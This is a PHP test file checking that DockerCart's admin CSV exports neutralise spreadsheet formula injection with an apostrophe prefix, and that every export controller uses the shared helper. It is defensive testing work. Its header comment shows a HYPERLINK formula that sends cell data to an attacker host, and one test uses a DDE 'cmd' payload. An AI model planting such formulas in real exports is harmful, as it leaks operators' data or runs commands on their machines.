<?php
/**
 * CSV exports must not execute spreadsheet formulas.
 *
 * Excel, LibreOffice and Google Sheets evaluate a cell that starts with `=`,
 * `+`, `-`, `@`, TAB or CR as a formula in a plain `.csv` attachment. Customer
 * names, order comments, newsletter sources and product models are
 * user-controlled, so
 *
 *     =HYPERLINK("http://attacker/?"&A1,"Invoice")
 *
 * in an abandoned-cart or order export turns the operator's download into a
 * credential leak. The standard mitigation is an apostrophe prefix, which the
 * spreadsheet displays as literal text.
 *
 * `Dockercart\Admin\Csv::cell()/line()/write()` is the single place that
 * implements it; the anchors below keep the six exports (plus the two inline
 * builders) wired to it.
 *
 * @package    DockerCart
 * @subpackage Tests
 */

declare(strict_types=1);

use Dockercart\Admin\Csv;

return [
	'csv: formula-leading cells get an apostrophe prefix' => static function (): void {
		foreach (array('=cmd|\' /C calc\'!A0', '+1', '-1', '@SUM(1)', "\tTAB", "\rCR") as $payload) {
			$cell = Csv::cell($payload);

			Assert::same("'" . $payload, $cell, 'must neutralise ' . json_encode($payload));
		}

		// Normal content is untouched, including values that merely contain a
		// formula character later on.
		foreach (array('Ann Lee', 'a=b', '1+1', 'cost - discount', '') as $value) {
			Assert::same($value, Csv::cell($value));
		}

		// A real number is data, not a formula — only strings are prefixed.
		Assert::same('-1', Csv::cell(-1));
		Assert::same('1.5', Csv::cell(1.5));
		Assert::same('', Csv::cell(null));
	},

	'csv: line() quotes RFC 4180 and applies cell() to every field' => static function (): void {
		$line = Csv::line(array('=1+1', 'a,b', 'say "hi"', 5));

		Assert::same("\"'=1+1\",\"a,b\",\"say \"\"hi\"\"\",\"5\"\r\n", $line);

		// Embedded line breaks stay inside the quoted cell.
		Assert::contains("\"line\nbreak\"", Csv::line(array("line\nbreak")));

		$bom_prefixed = "\xEF\xBB\xBF" . Csv::line(array('x'));
		Assert::true(str_starts_with($bom_prefixed, "\xEF\xBB\xBF"));
	},

	'csv: write() streams the same hardening through fputcsv' => static function (): void {
		$handle = fopen('php://temp', 'r+');

		Assert::true($handle !== false);

		Csv::write($handle, array('@cmd', 'plain', 42));

		rewind($handle);
		$line = (string)stream_get_contents($handle);
		fclose($handle);

		Assert::contains("'@cmd", $line, 'fputcsv must receive the hardened cell');
		Assert::contains('plain', $line);
		Assert::notContains('""@cmd', $line);
	},

	'csv: every export goes through the helper' => static function (): void {
		$line_exports = array(
			'upload/admin/controller/sale/order.php',
			'upload/admin/controller/sale/return.php',
			'upload/admin/controller/sale/order_abandoned.php',
		);

		foreach ($line_exports as $file) {
			$source = repo_file($file);

			Assert::contains('\\Dockercart\\Admin\\Csv::line(', $source, $file . ' must build CSV lines with Csv::line()');
			Assert::notContains('private function csvLine(', $source, $file . ' must not keep its own CSV builder');
		}

		$stream_exports = array(
			'upload/admin/controller/warehouse/stock.php',
			'upload/admin/controller/warehouse/supplier_orders.php',
			'upload/admin/controller/extension/module/dockercart_newsletter.php',
		);

		foreach ($stream_exports as $file) {
			$source = repo_file($file);

			Assert::contains('\\Dockercart\\Admin\\Csv::write(', $source, $file . ' must stream CSV with Csv::write()');
			Assert::notContains('fputcsv(', $source, $file . ' must not call fputcsv() directly');
		}

		// Two smaller exports share the inline builder; both must harden it.
		foreach (array('upload/admin/controller/design/seo_url.php', 'upload/admin/controller/extension/module/dockercart_search.php') as $file) {
			$source = repo_file($file);

			Assert::contains('Csv::cell(', $source, $file . ' must harden its csvField()');
		}
	},
];
